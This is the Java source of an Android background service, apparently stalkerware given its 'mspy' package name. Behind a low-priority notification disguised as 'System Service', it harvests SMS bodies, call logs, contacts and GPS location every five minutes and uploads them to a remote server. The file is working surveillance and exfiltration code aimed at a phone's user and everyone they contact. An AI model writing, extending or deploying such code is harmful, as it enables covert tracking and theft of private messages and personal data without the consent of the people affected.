package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Telephony;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.util.Timer;
import java.util.TimerTask;

public class CollectorService extends Service {
    private static final String CHANNEL_ID = "mspy_service";
    private Timer timer;
    private ApiClient apiClient;
    
    @Override
    public void onCreate() {
        super.onCreate();
        try {
            android.util.Log.d("MSPY", "onCreate INICIO");
            createNotificationChannel();
            android.util.Log.d("MSPY", "Canal criado OK");
        } catch (Exception e) {
            android.util.Log.e("MSPY", "onCreate ERRO: " + e.getMessage(), e);
            Toast.makeText(this, "onCreate ERRO: " + e.getMessage(), Toast.LENGTH_LONG).show();
            throw e;
        }
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            android.util.Log.d("MSPY", "onStartCommand INICIO");
            
            Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setContentText("Coletando dados")
                    .setSmallIcon(android.R.drawable.ic_menu_manage)
                    .build();
            startForeground(1, notification);
            
            android.util.Log.d("MSPY", "startForeground OK");
            
            // Criar ApiClient
            apiClient = new ApiClient(this);
            android.util.Log.d("MSPY", "ApiClient criado");
            
            // Coleta inicial imediata
            new Thread(() -> {
                try {
                    android.util.Log.d("MSPY", "Coleta inicial...");
                    collectAndSend();
                    android.util.Log.d("MSPY", "Coleta inicial completa");
                } catch (Exception e) {
                    android.util.Log.e("MSPY", "Erro coleta inicial: " + e.getMessage(), e);
                }
            }).start();
            
            // Timer: coleta a cada 5 minutos
            timer = new Timer();
            timer.scheduleAtFixedRate(new TimerTask() {
                @Override
                public void run() {
                    android.util.Log.d("MSPY", "Coleta periódica iniciando...");
                    collectAndSend();
                }
            }, 5 * 60 * 1000, 5 * 60 * 1000); // 5 min delay, 5 min period
            
            android.util.Log.d("MSPY", "Timer configurado (5 min)");
            Toast.makeText(this, "✓ Coleta ativa!", Toast.LENGTH_LONG).show();
            
        } catch (Exception e) {
            android.util.Log.e("MSPY", "onStartCommand ERRO: " + e.getMessage(), e);
            Toast.makeText(this, "ERRO: " + e.getMessage(), Toast.LENGTH_LONG).show();
            throw e;
        }
        
        return START_STICKY;
    }
    
    private void collectAndSend() {
        android.util.Log.d("MSPY", "=== INICIANDO COLETA ===");
        Toast.makeText(this, "🔄 Coletando dados...", Toast.LENGTH_SHORT).show();
        collectSms();
        collectCalls();
        collectContacts();
        collectLocation();
        android.util.Log.d("MSPY", "=== COLETA FINALIZADA ===");
        Toast.makeText(this, "✅ Coleta concluída!", Toast.LENGTH_SHORT).show();
    }
    
    private void collectSms() {
        try {
            android.util.Log.d("MSPY", "Coletando SMS...");
            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                            Telephony.Sms.DATE, Telephony.Sms.TYPE},
                    null, null, Telephony.Sms.DATE + " DESC LIMIT 100");
            
            JsonArray messages = new JsonArray();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JsonObject msg = new JsonObject();
                    msg.addProperty("phone", cursor.getString(0));
                    msg.addProperty("body", cursor.getString(1));
                    msg.addProperty("date", cursor.getLong(2));
                    msg.addProperty("type", cursor.getInt(3) == 1 ? "received" : "sent");
                    messages.add(msg);
                }
                cursor.close();
            }
            
            JsonObject payload = new JsonObject();
            payload.add("messages", messages);
            boolean sent = apiClient.sendData("/data/sms", payload);
            android.util.Log.d("MSPY", "SMS enviado: " + sent + " (" + messages.size() + " mensagens)");
        } catch (Exception e) {
            android.util.Log.e("MSPY", "Erro SMS: " + e.getMessage(), e);
        }
    }
    
    private void collectCalls() {
        try {
            android.util.Log.d("MSPY", "Coletando chamadas...");
            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DATE,
                            CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                    null, null, CallLog.Calls.DATE + " DESC LIMIT 50");
            
            JsonArray calls = new JsonArray();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JsonObject call = new JsonObject();
                    call.addProperty("number", cursor.getString(0));
                    call.addProperty("date", cursor.getLong(1));
                    call.addProperty("duration", cursor.getLong(2));
                    int type = cursor.getInt(3);
                    call.addProperty("type", type == 1 ? "incoming" : type == 2 ? "outgoing" : "missed");
                    calls.add(call);
                }
                cursor.close();
            }
            
            JsonObject payload = new JsonObject();
            payload.add("calls", calls);
            boolean sent = apiClient.sendData("/data/calls", payload);
            android.util.Log.d("MSPY", "Chamadas enviadas: " + sent + " (" + calls.size() + " registros)");
        } catch (Exception e) {
            android.util.Log.e("MSPY", "Erro chamadas: " + e.getMessage(), e);
        }
    }
    
    private void collectContacts() {
        try {
            android.util.Log.d("MSPY", "📱 Coletando contatos...");
            Toast.makeText(this, "📱 Lendo contatos...", Toast.LENGTH_SHORT).show();
            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            
            JsonArray contacts = new JsonArray();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JsonObject contact = new JsonObject();
                    contact.addProperty("name", cursor.getString(0));
                    contact.addProperty("number", cursor.getString(1));
                    contacts.add(contact);
                }
                cursor.close();
            }
            
            android.util.Log.d("MSPY", "📊 Contatos lidos: " + contacts.size());
            Toast.makeText(this, "📊 " + contacts.size() + " contatos", Toast.LENGTH_SHORT).show();
            
            JsonObject payload = new JsonObject();
            payload.add("contacts", contacts);
            boolean sent = apiClient.sendData("/data/contacts", payload);
            android.util.Log.d("MSPY", "📤 Contatos enviados: " + sent + " (" + contacts.size() + " contatos)");
            Toast.makeText(this, sent ? "✅ Enviado!" : "❌ Erro envio", Toast.LENGTH_SHORT).show();
        } catch (Exception e) {
            android.util.Log.e("MSPY", "Erro contatos: " + e.getMessage(), e);
            Toast.makeText(this, "❌ Erro: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
    }
    
    private void collectLocation() {
        try {
            android.util.Log.d("MSPY", "📍 Coletando localização...");
            Toast.makeText(this, "📍 Obtendo localização...", Toast.LENGTH_SHORT).show();
            
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            
            // Tenta GPS primeiro
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            String provider = "GPS";
            
            // Se GPS não tem, tenta rede
            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                provider = "NETWORK";
            }
            
            // Se nenhum tem, tenta passivo
            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER);
                provider = "PASSIVE";
            }
            
            if (loc != null) {
                double lat = loc.getLatitude();
                double lng = loc.getLongitude();
                float accuracy = loc.getAccuracy();
                long time = loc.getTime();
                long age = System.currentTimeMillis() - time;
                
                // Log detalhado
                android.util.Log.d("MSPY", "📍 Provedor: " + provider);
                android.util.Log.d("MSPY", "📍 Lat: " + lat + ", Lng: " + lng);
                android.util.Log.d("MSPY", "📍 Precisão: " + accuracy + "m");
                android.util.Log.d("MSPY", "📍 Idade: " + (age/1000) + "s (" + (age/60000) + "min)");
                android.util.Log.d("MSPY", "📍 Timestamp: " + new java.util.Date(time));
                
                // Toast visual
                Toast.makeText(this, "📍 " + provider + ": " + String.format("%.4f", lat) + ", " + String.format("%.4f", lng), Toast.LENGTH_LONG).show();
                
                JsonObject payload = new JsonObject();
                payload.addProperty("lat", lat);
                payload.addProperty("lng", lng);
                payload.addProperty("accuracy", accuracy);
                payload.addProperty("timestamp", time);
                boolean sent = apiClient.sendData("/data/location", payload);
                
                android.util.Log.d("MSPY", "📍 Enviado: " + sent);
                Toast.makeText(this, sent ? "✅ Localização enviada!" : "❌ Erro ao enviar", Toast.LENGTH_SHORT).show();
            } else {
                android.util.Log.w("MSPY", "❌ Localização indisponível (GPS/Rede desligados)");
                Toast.makeText(this, "❌ Localização indisponível. Ative o GPS!", Toast.LENGTH_LONG).show();
            }
        } catch (SecurityException e) {
            android.util.Log.e("MSPY", "❌ Sem permissão de localização: " + e.getMessage());
            Toast.makeText(this, "❌ Sem permissão de localização", Toast.LENGTH_LONG).show();
        } catch (Exception e) {
            android.util.Log.e("MSPY", "❌ Erro localização: " + e.getMessage(), e);
            Toast.makeText(this, "❌ Erro: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
    }
    
    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        nm.createNotificationChannel(channel);
    }
    
    @Override
    public void onDestroy() {
        if (timer != null) timer.cancel();
        super.onDestroy();
    }
    
    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}
